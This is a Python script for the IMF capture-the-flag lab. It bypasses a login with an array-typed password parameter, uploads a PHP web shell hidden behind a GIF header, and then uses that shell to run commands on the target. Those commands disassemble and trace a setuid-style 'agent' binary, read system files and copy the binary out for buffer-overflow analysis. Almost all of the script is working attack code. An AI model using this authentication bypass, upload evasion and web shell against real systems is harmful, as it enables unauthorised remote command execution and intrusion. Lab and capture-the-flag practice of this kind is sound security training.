#!/usr/bin/env python3
"""IMF CTF - Agent binary buffer overflow analysis"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# Full report function disassembly
print("=== report function ===")
print(cmd("objdump -d /usr/local/bin/agent | sed -n '/<report>/,/^$/p'"))

# Full requestextraction function
print("\n=== requestextraction function ===")
print(cmd("objdump -d /usr/local/bin/agent | sed -n '/<requestextraction>/,/^$/p'"))

# Full main function
print("\n=== main function ===")
print(cmd("objdump -d /usr/local/bin/agent | sed -n '/<main>/,/^$/p'"))

# Check ASLR status
print("\n=== ASLR ===")
print(cmd("cat /proc/sys/kernel/randomize_va_space"))

# Check .htaccess in uploads
print("\n=== uploads .htaccess ===")
print(cmd("cat /var/www/html/imfadministrator/uploads/.htaccess"))

# Download agent binary for local analysis
print("\n=== Copy agent to /tmp for download ===")
print(cmd("cp /usr/local/bin/agent /var/www/html/imfadministrator/uploads/agent.bin"))

# Use ltrace to see function calls
print("\n=== ltrace with valid ID ===")
print(cmd('echo -e "48093572\n3\nAAAABBBBCCCCDDDD\n0" | ltrace -e fgets,strncmp,asprintf /usr/local/bin/agent 2>&1 | head -20'))
